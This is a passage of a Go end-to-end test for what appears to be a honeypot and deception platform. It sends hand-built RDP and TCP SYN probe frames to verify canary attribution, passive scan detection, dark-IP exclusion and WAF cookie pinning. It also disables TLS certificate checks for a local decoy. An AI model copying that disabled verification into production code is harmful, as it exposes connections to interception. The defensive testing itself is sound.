	x224CR := []byte{0, 0xe0, 0, 0, 0x12, 0x34, 0}
	x224CR = append(x224CR, []byte("Cookie: mstshash=rdp_9x8y7\r\n")...)
	x224CR = append(x224CR, 0x01, 0x00, 0x08, 0x00, 0x03, 0x00, 0x00, 0x00)
	x224CR[0] = byte(len(x224CR) - 1)
	tpkt := append([]byte{0x03, 0x00, byte((len(x224CR) + 4) >> 8), byte(len(x224CR) + 4)}, x224CR...)
	if _, err := rdpConn.Write(tpkt); err != nil {
		t.Fatal(err)
	}
	var ccHdr [4]byte
	if _, err := io.ReadFull(rdpConn, ccHdr[:]); err != nil {
		t.Fatal(err)
	}
	ccBody := make([]byte, int(binary.BigEndian.Uint16(ccHdr[2:4]))-4)
	if _, err := io.ReadFull(rdpConn, ccBody); err != nil {
		t.Fatal(err)
	}

	rdpTLS := tls.Client(rdpConn, &tls.Config{InsecureSkipVerify: true, ServerName: "rdp.corp.local"}) // #nosec G402 -- local decoy
	if err := rdpTLS.Handshake(); err != nil {
		t.Fatalf("RDP PROTOCOL_SSL TLS upgrade failed: %v", err)
	}
	_, _ = rdpTLS.Write(append(append([]byte("NTLMSSP\x00"), 1, 0, 0, 0, 7, 0x82, 8, 0), make([]byte, 16)...))

	liveRDPUserEv := e2eWaitPotEvent(t, rdpEvents, "rdp.username")
	liveRDPTLSEv := e2eWaitPotEvent(t, rdpEvents, "rdp.tls")
	if fp, ok := liveRDPTLSEv.Payload["client_fp"].(map[string]any); !ok || fp["kind"] != "ja3" {
		t.Fatalf("rdp.tls missing JA3 client_fp: %+v", liveRDPTLSEv.Payload)
	}
	rdpEvID := e2eIngestLiveEvent(t, api, linuxNode.ID, "", "203.0.113.88", liveRDPUserEv)
	_, rdpDoc := doAuthedJSON(t, router, adminToken, http.MethodGet, "/api/v1/events/"+rdpEvID, nil)
	rdpAttr, ok := rdpDoc["data"].(map[string]any)["canary_attribution"].(map[string]any)
	if !ok || rdpAttr["breadcrumb_id"] != rdpBCID {
		t.Fatalf("expected 9-char mstshash RDP Canary attribution to %s, got %+v", rdpBCID, rdpDoc["data"])
	}

	// 3. Sense cBPF Filter + Passive TCP SYN Stack Fingerprinting -> Ingested port.scan -> Dark-IP Passively-Observed Live-Host Exclusion!
	winSYNOpts := []byte{0x02, 0x04, 0x05, 0xb4, 0x01, 0x03, 0x03, 0x08, 0x01, 0x01, 0x04, 0x02}
	tcpLen := 20 + len(winSYNOpts)
	synFrame := make([]byte, 14+20+tcpLen)
	binary.BigEndian.PutUint16(synFrame[12:14], 0x0800)
	synFrame[14] = 0x45
	synFrame[14+8] = 128 // Windows TTL
	synFrame[14+9] = 6   // TCP
	copy(synFrame[14+12:14+16], []byte{198, 51, 100, 5})
	copy(synFrame[14+16:14+20], []byte{198, 51, 100, 3})
	binary.BigEndian.PutUint16(synFrame[34:36], 54000)
	binary.BigEndian.PutUint16(synFrame[36:38], 445)
	synFrame[34+12] = byte((tcpLen / 4) << 4)
	synFrame[34+13] = 0x02 // SYN
	binary.BigEndian.PutUint16(synFrame[34+14:34+16], 64240)
	copy(synFrame[34+20:], winSYNOpts)

	if sense.EvaluateBPF(sense.SenseBPFFilter(), synFrame, 0) == 0 {
		t.Fatal("SenseBPFFilter unexpectedly dropped ingress IPv4 TCP SYN frame")
	}
	probe, ok := sense.DecodePacket(synFrame)
	if !ok || probe.StackHint != sense.StackHintWindows || probe.MSS != 1460 {
		t.Fatalf("unexpected sense TCP SYN fingerprint: ok=%v probe=%+v", ok, probe)
	}
	detEngine, err := sense.NewDetector(protocol.SenseConfig{TCPEnabled: true, DistinctPorts: 3, WindowSeconds: 10, CooldownSeconds: 30})
	if err != nil {
		t.Fatal(err)
	}
	now := time.Now().UTC()
	var det *sense.Detection
	for i, dport := range []int{135, 139, 445} {
		p := probe
		p.DestPort = dport
		det = detEngine.Observe(now.Add(time.Duration(i)*time.Second), p)
	}
	if det == nil {
		t.Fatal("expected passive scan detection")
	}
	sensePayload := sense.BuildDetectionPayload(*det)
	if sensePayload["stack_hint"] != sense.StackHintWindows {
		t.Fatalf("sense payload missing stack_hint=windows: %+v", sensePayload)
	}
	ingSenseCode, _ := ingestRequest(t, api, linuxNode.ID, map[string]any{
		"event_id":   uuid.NewString(),
		"service":    "sense",
		"event_type": "port.scan",
		"ts":         now.Unix(),
		"src":        map[string]any{"ip": "198.51.100.5", "port": 54000},
		"dst":        map[string]any{"ip": "198.51.100.3", "port": 445},
		"payload":    sensePayload,
		"tags":       []string{"scan", "passive", "tcp"},
	})
	if ingSenseCode != http.StatusOK {
		t.Fatalf("ingest sense port.scan failed: %d", ingSenseCode)
	}

	pCode, pDoc := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/steering/dark-ip/candidates:preview", map[string]any{
		"network_domain_id": dom.ID,
		"cidr":              "198.51.100.0/29",
	})
	if pCode != http.StatusOK {
		t.Fatalf("candidates:preview failed: %d %v", pCode, pDoc)
	}
	rawPreview, _ := json.Marshal(pDoc)
	if strings.Contains(string(rawPreview), `"candidates":["198.51.100.4","198.51.100.5"`) || !strings.Contains(string(rawPreview), steering.ReasonPassivelyObservedHost) {
		t.Fatalf("expected 198.51.100.5 excluded as %s, got %s", steering.ReasonPassivelyObservedHost, string(rawPreview))
	}

	// 4. L7 Session-Sticky WAF Steering Snippets include hn_tract_sid cookie pinning.
	var wafPot store.PotInstance
	if err := api.db.Where("node_id = ? AND service_code = ?", linuxNode.ID, "http").First(&wafPot).Error; err != nil {
		wafPot = store.PotInstance{
			Base: store.NewBase(), NodeID: linuxNode.ID, ServiceCode: "http",
			Name: "waf-http-target", Port: 18088, DesiredStatus: "running",
		}
		if err := api.db.Create(&wafPot).Error; err != nil {
			t.Fatal(err)
		}
	}
	cCode, cDoc := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/steering/traction/connectors", map[string]any{
		"name":                "e2e-sticky-openresty",
		"network_domain_id":   dom.ID,
		"kind":                "openresty",
		"sync_mode":           "pull",
		"enabled":             true,
		"target_pot_id":       wafPot.ID,
		"target_upstream":     "198.51.100.4:18088",
		"trusted_proxy_cidrs": []string{"198.51.100.1/32"},
		"require_signature":   true,
	})
	if cCode != http.StatusCreated {
		t.Fatalf("create traction connector failed: %d %v", cCode, cDoc)
	}
	connID := cDoc["data"].(map[string]any)["id"].(string)
	sCode, sDoc := doAuthedJSON(t, router, adminToken, http.MethodGet, "/api/v1/steering/traction/connectors/"+connID+"/snippets", nil)
	if sCode != http.StatusOK {
		t.Fatalf("get WAF snippets failed: %d %v", sCode, sDoc)
	}
	rawSnippets, _ := json.Marshal(sDoc)
	if !strings.Contains(string(rawSnippets), steering.TractionSessionCookie) {
		t.Fatalf("expected WAF snippets to include %s session-sticky cookie, got %s", steering.TractionSessionCookie, string(rawSnippets))
	}
}
